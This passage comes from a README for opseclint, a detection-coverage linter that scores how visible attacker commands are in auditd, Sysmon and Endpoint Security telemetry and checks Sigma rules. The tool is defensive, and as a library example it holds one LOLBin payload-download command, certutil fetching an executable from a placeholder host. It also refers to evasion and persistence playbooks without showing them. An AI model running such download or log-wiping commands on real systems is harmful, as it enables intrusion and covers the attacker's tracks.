reproducible run (`version` defaults to `latest`):

```yaml
- uses: ezekiellabs/opseclint@v1
  with:
    path: examples/
    platform: linux-auditd # or windows-sysmon | macos-es
    fail-threshold: "75" # optional: fail the job on a loud action
    sarif-file: opseclint.sarif # optional: emit SARIF...

- uses: github/codeql-action/upload-sarif@v4 # ...then upload it
  with:
    sarif_file: opseclint.sarif
```

### Detectability score

A 0–100 estimate of how strongly an action surfaces in defensive telemetry
(higher = louder), bucketed as:

| Score  | Severity |
| ------ | -------- |
| 0–24   | LOW      |
| 25–49  | MEDIUM   |
| 50–74  | HIGH     |
| 75–100 | CRITICAL |

`--ci` turns this into a gate: it exits non-zero when the loudest modeled action
meets or exceeds `--threshold`, so a team can fail a pipeline on tradecraft that
exceeds an agreed noise budget.

### How it works

1. **Parser** (`parser.rs`): quote-aware tokenizer that strips comments and
   `VAR=value` assignments, splits on control operators, unwraps `sudo`/`env`/…,
   and resolves each segment to a program + arguments. A preprocessing pass joins
   line continuations, resolves commands hidden in `$(...)`/backtick
   substitutions, and handles here-docs (body skipped as data unless it feeds a
   shell interpreter).
2. **Knowledge base** (`data/knowledge*.json`): one KB per platform; each entry
   maps a command (or a raw pattern) to ATT&CK techniques, the telemetry it
   emits, representative Sigma-style detections, and a detectability score.
3. **Analyzer** (`analyzer.rs`): matches every action against the KB,
   deduplicates per line, and ranks findings loudest-first.
4. **Report** (`report.rs`): terminal, JSON, or SARIF output, plus the CI gate.

Steps 1–3 live in [`opseclint-core`](crates/opseclint-core); step 4 is this
binary. All KBs are embedded at compile time, so opseclint ships as a single
static binary with no runtime dependencies. Adding coverage is a data change,
not a code change. See [CONTRIBUTING.md](CONTRIBUTING.md).

### Use it as a library

The knowledge base, the `match` engine, and the Sigma evaluator are published
as [`opseclint-core`](https://crates.io/crates/opseclint-core) — the same code
this binary runs, for tools that need to answer "what would a defender see?"
somewhere other than a terminal.

```rust
use opseclint_core::{analyzer, kb, Platform};

let kb = kb::load(Platform::WindowsSysmon)?;
let report = analyzer::analyze("certutil -urlcache -f http://x/a.exe a.exe", &kb);
```

One caveat carries over, and it matters more in a library than in a report a
human reads: rule evaluation is three-valued. `INDETERMINATE` means the input
could not answer the question — treat it as its own verdict, never as "not
detected". Full docs at [docs.rs/opseclint-core](https://docs.rs/opseclint-core).

### Use it from an agent

[`opseclint-mcp`](crates/opseclint-mcp) is an [MCP](https://modelcontextprotocol.io)
server over the same knowledge base, so an agent doing security work can ask
what a command emits instead of guessing.

```sh
cargo install opseclint-mcp
```

```json
{
  "mcpServers": {
    "opseclint": { "command": "opseclint-mcp" }
  }
}
```

Six tools: `analyze_command`, `lookup_technique`, `evaluate_sigma_rule`,
`explain_sigma_rule` (the `--explain` analysis, with your own benign commands
passed inline), `check_feasibility` (the `--feasibility` analysis: an auditd or
Sysmon config, or a SIEM field list with its scope, plus Sigma rules in,
`dead` / `live` / `unknown` / `not_analyzed` out), and `describe_coverage`. It speaks stdio, makes no network calls, and reads no
files — rules and configs are passed inline rather than by path.

[![ezekiellabs/opseclint MCP server](https://glama.ai/mcp/servers/ezekiellabs/opseclint/badges/score.svg)](https://glama.ai/mcp/servers/ezekiellabs/opseclint)

The server is also listed on [Glama](https://glama.ai/mcp/servers/ezekiellabs/opseclint),
where you can browse its tools, check its quality score, and try it in the
[MCP Inspector](https://glama.ai/mcp/inspector) before installing.

The three-valued caveat above becomes the whole design here. Agents amplify
whatever they are given, so an `indeterminate` silently rounded to "not
detected" is worse than no answer at all: it manufactures evidence of stealth
out of an honest abstention. No result field is a boolean about detection,
every result carries a `limits` list naming what it does not establish, and
`describe_coverage` exists so "nothing matched" is always distinguishable from
"not modeled".

Try it against the [`examples/`](examples/) playbooks:

```bash
opseclint examples/recon.sh                                      # post-compromise recon (Linux)
opseclint examples/persistence.sh                                # accounts, cron, systemd, ld.so.preload, …
opseclint examples/defense-evasion.sh                            # SELinux/firewall/auditd off, log & history wiping
opseclint examples/windows-postex.ps1 --platform windows-sysmon  # Windows LOLBins, credential access
opseclint examples/macos-postex.sh    --platform macos-es        # keychain, Gatekeeper, launchd
```

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- WHAT'S SHIPPED -->

## What's shipped

- Three platforms: Linux/auditd, Windows/Sysmon, macOS/Endpoint Security
- Real SigmaHQ enrichment with an on-disk cache
- Detection claims proven in CI, not asserted: every knowledge-base Sigma claim is checked against a real rule from a pinned SigmaHQ revision ([`.ci/sigma-ref`](.ci/sigma-ref)). On all three platforms the count of claims no rule substantiates is **zero**, and CI fails the build if that number rises, if a verdict gets worse, or if a change adds a claim the ruleset refutes. An entry that cannot reach a real rule makes no claim at all
- SARIF output → GitHub code scanning
- Distribution: crates.io, prebuilt binaries, a GitHub Action, and a GHCR image
- [`opseclint-core`](crates/opseclint-core): the knowledge base, `match` engine, and Sigma evaluator as a library, with this binary as its first consumer
- [`opseclint-mcp`](crates/opseclint-mcp): an MCP server over the same knowledge base, designed so an agent cannot silently turn an `INDETERMINATE` into a claim of stealth
- [Sigma rule-logic evaluator](docs/design/rule-logic-evaluator.md): three-valued `FIRES` / `NO-FIRE` / `INDETERMINATE`, via `--check-rule`
- `--coverage-gaps`: flag actions whose techniques have rules but where none fire
- Explain a rule: the ways a Sigma rule can fire, with a confirmed example command for each where one can be built, and what it hits in a benign corpus (built-in or your own), via `--explain`
- Regression tests for a ruleset: labeled `match:` / `nomatch:` command lines per rule, the benign corpus, and the knowledge base's attack commands, gated in CI or against a saved baseline, via `--regression`
- [Lint for Sigma rules](docs/design/lint.md): rules that can never fire, filters that do nothing, near-unconditional matches, and rules another rule duplicates or covers, via `--lint`
- [Detection feasibility](docs/design/detection-feasibility.md): which Sigma rules can never fire given a host's auditd or Sysmon config, or a SIEM's indexed fields, via `--feasibility`
- macOS/Endpoint Security KB at breadth parity with Linux/Windows (66 entries)
- Sigma's auditd rules answered with auditd's own records: `SYSCALL`, `EXECVE`
  and one `PATH` per file touched, synthesized from a command line and asked
  separately, because a rule's search terms describe one record rather than an
  event. A path field synthesized from a basename abstains where the rule asks
  about the directory, instead of reading as a refusal
- [EDR-specific telemetry mappings](#edr-telemetry---edr): CrowdStrike, Defender, SentinelOne, Elastic via `--edr`
- Linux/Windows KBs with cloud, container/Kubernetes, LOLBin, and modern persistence/evasion coverage (83 / 84 entries)
- [Coverage diff](#coverage-diff---diff): compare a run against a saved report to see what coverage changed, via `--diff`
- ATT&CK Navigator layer export: visualize technique coverage on the MITRE matrix, via `--navigator`
- Gap-to-rule scaffolding: generate a starter Sigma rule for a modeled action (or a `--coverage-gaps` blind spot), via `--scaffold` — one rule per log source the action shows up in, so an entry with an `event` axis also scaffolds its `network_connection` / `file_event` / `registry_set` rule
- [Ingest real telemetry](docs/design/telemetry-ingest.md): map recorded sensor events back to techniques and coverage, via `--telemetry` — Windows Sysmon Event ID 1 JSON, Linux auditd `execve` logs, and macOS Endpoint Security `NOTIFY_EXEC` (`eslogger`); non-execution network/file/registry events on every format, correlated to the process that caused them or matched standalone against the knowledge base's `event` axis; with `--sigma`, evaluate detections against the real event so parent/integrity/working-directory-keyed rules resolve instead of reading indeterminate

### Next

Honest about what isn't done yet:

- **Sigma modifiers `base64`, `utf16`/`utf16le`/`wide`, `fieldref`, `expand`**
  still evaluate to `Unknown`
  ([design note](docs/design/rule-logic-evaluator.md)). Each is a distinct
  token: a rule written with `utf16le` is as unsupported as one written with
  `wide`.
  `re`, `cidr`, `base64offset` and `windash` are implemented; an unsupported
  token anywhere in a chain still gates the whole field match, which is what
  keeps a UTF-16 rule from being answered with ASCII needles.
- **Rules are indexed by exact technique id, so a rule tagged with a parent
  technique is never a candidate for its sub-technique.** SigmaHQ's
  "Suspicious Invocation of Shell via AWK - Linux" is tagged `attack.t1059`;
  the knowledge base's `awk-system-exec` declares `T1059.004`, and the two
  never meet. This is systemic, not one entry's bad luck: 53 of the 98
  distinct ATT&CK tags on SigmaHQ's Linux rules are bare parents. Rolling
  parents up moves 16 claims across two platforms, most of them into
  `UNVERIFIED`, so it is a campaign of its own rather than a flag.
- **Field-shape mismatch, not modifiers, is what makes Windows claims read
  `INDETERMINATE`.** Of 49 indeterminate Windows entries, all 49 reference a
  field a command line cannot carry — `EventID`, `Description`,
  `Provider_Name`, `Hashes`, `ParentImage`. Richer telemetry ingest, not
  evaluator features, is what moves that number. Linux used to read the same
  way and no longer does: its rules were auditd-shaped, and auditd's fields
  *are* derivable from a command line.
- **Five Linux claims stay unproven by design.** `exe` is auditd's resolved
  executable, and a symlinked tool (`insmod` → `/usr/bin/kmod`) differs from
  its command name in the basename, not merely the directory. `SYSCALL` names
  one call out of the many a process makes, so an execve implies nothing about
  the `sysinfo` a rule asks after. `key` is the tag on the host's own audit
  rule. Guessing any of the three would refute rules that really do fire;
  recorded telemetry resolves the first two.
- **`--feasibility` reads auditd and Sysmon configs and SIEM field lists, not
  ESF.** ESF is deprioritized: 67 of SigmaHQ's 69 macOS rules are
  `process_creation`, so a subscription list would move little. A field list
  checks that fields exist, not their values, and knows only the renames in
  its ECS / CIM table plus `--siem-field-map`. Linux
  `process_creation` is assessed only with `--process-creation auditd`, and
  only through auditd; a host that feeds it from another sensor still reads
  `NOT-ANALYZED`.
- **`--explain` reads each command of a compound line with the whole line as
  its `CommandLine`**, as every rule check here does. So `cd /var/log && rm -rf
  target/debug` fires SigmaHQ's "Linux Logs Clearing Attempts" in the benign
  corpus, though the `rm` process's own command line never mentions
  `/var/log`. The built-in corpus is also small; bring your own with
  `--benign`.
- **`registry` event matching is Windows-only in practice.** The class is
  platform-general and the `event` axis now works on all three formats, but
  only Sysmon reports a registry event — no auditd or ESF equivalent exists to
  match against.
- **`--scaffold` lowers the `event` axis approximately.** An entry carrying one
  scaffolds a second rule under its class's logsource, but `word` and
  `path_under` have no Sigma equivalent and stand in as `|contains` and
  `|startswith` — broader than opseclint's own match, never narrower. So is a
  dropped `not`. Each is flagged with a `# NOTE:` in the rule rather than
  passed off as exact.

See [CHANGELOG.md](CHANGELOG.md) for release history. Have an idea or a gap to
report? Open a [coverage request][coverage-url] or start a
[discussion][discussions-url].

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- CONTRIBUTING -->

## Contributing

Contributions make the open-source community an amazing place to learn and
create. The most valuable contributions here are **new detection coverage** and
**false-positive/negative fixes** (most of which are data changes, not code).

1. Fork the project
2. Create your feature branch (`git checkout -b feat/amazing-coverage`)
3. Run the gates: `cargo fmt --all --check`, `cargo clippy --all-targets -- -D warnings`, `cargo test`
4. Commit your changes (`git commit -m 'Add some amazing coverage'`)
5. Push to the branch (`git push origin feat/amazing-coverage`)
6. Open a Pull Request

See [CONTRIBUTING.md](CONTRIBUTING.md) for the knowledge-base entry schema and
conventions. By participating you agree to the
[Code of Conduct](CODE_OF_CONDUCT.md).

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- LICENSE -->

## License

Distributed under the MIT License. See [`LICENSE`](LICENSE) for more information.

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- CONTACT -->

## Contact

Garrett Allen — [@Gerrrt](https://github.com/Gerrrt)

Project Link: [https://github.com/ezekiellabs/opseclint](https://github.com/ezekiellabs/opseclint)

<p align="right">(<a href="#readme-top">back to top</a>)</p>

<!-- ACKNOWLEDGMENTS -->

## Acknowledgments

- [MITRE ATT&CK][attack-url] — the technique taxonomy opseclint maps to
- [SigmaHQ][sigma-url] — the open detection-rule standard behind `--sigma`

<p align="right">(<a href="#readme-top">back to top</a>)</p>

> **Detection references in the seed KB are representative** of publicly available
> Sigma logic and should be validated against your deployed ruleset before you
> rely on them.

<!-- MARKDOWN LINKS & IMAGES -->

[crates-shield]: https://img.shields.io/crates/v/opseclint?style=flat-square&logo=rust&label=crates.io&color=E37602
[crates-url]: https://crates.io/crates/opseclint
[downloads-shield]: https://img.shields.io/crates/d/opseclint?style=flat-square&logo=rust&label=downloads
[downloads-url]: https://crates.io/crates/opseclint
[ci-shield]: https://img.shields.io/github/actions/workflow/status/ezekiellabs/opseclint/ci.yml?branch=main&style=flat-square&logo=githubactions&logoColor=white&label=CI
[ci-url]: https://github.com/ezekiellabs/opseclint/actions/workflows/ci.yml
[marketplace-shield]: https://img.shields.io/badge/Marketplace-opseclint-2ea44f?style=flat-square&logo=github
[marketplace-url]: https://github.com/marketplace/actions/opseclint-detection-coverage
[stars-shield]: https://img.shields.io/github/stars/ezekiellabs/opseclint?style=flat-square&logo=github
[stars-url]: https://github.com/ezekiellabs/opseclint/stargazers
[issues-shield]: https://img.shields.io/github/issues/ezekiellabs/opseclint?style=flat-square&logo=github
[issues-url]: https://github.com/ezekiellabs/opseclint/issues
[coverage-url]: https://github.com/ezekiellabs/opseclint/issues/new?labels=detection-logic&template=coverage_request.yml
[discussions-url]: https://github.com/ezekiellabs/opseclint/discussions
[license-shield]: https://img.shields.io/github/license/ezekiellabs/opseclint?style=flat-square
[license-url]: https://github.com/ezekiellabs/opseclint/blob/main/LICENSE
[releases-url]: https://github.com/ezekiellabs/opseclint/releases
[rust-shield]: https://img.shields.io/badge/Rust-000000?style=flat-square&logo=rust&logoColor=white
[rust-url]: https://www.rust-lang.org
[attack-shield]: https://img.shields.io/badge/MITRE_ATT%26CK-C1272D?style=flat-square
[attack-url]: https://attack.mitre.org/
[sigma-shield]: https://img.shields.io/badge/Sigma-2088FF?style=flat-square
[sigma-url]: https://github.com/SigmaHQ/sigma
[sarif-shield]: https://img.shields.io/badge/SARIF_2.1.0-000000?style=flat-square
[sarif-url]: https://sarifweb.azurewebsites.net/
